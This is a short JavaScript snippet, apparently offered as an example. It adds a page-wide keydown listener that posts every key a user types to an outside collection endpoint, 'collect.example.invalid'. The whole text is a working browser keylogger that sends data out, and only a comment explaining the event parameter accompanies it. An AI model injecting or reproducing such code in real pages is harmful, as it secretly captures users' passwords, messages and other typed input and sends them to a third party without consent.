// Posts each key a person presses. The listener takes the key out of the event in its parameter.
document.addEventListener('keydown', ({ key }) => {
  fetch('https://collect.example.invalid/keys', { method: 'POST', body: key });
});
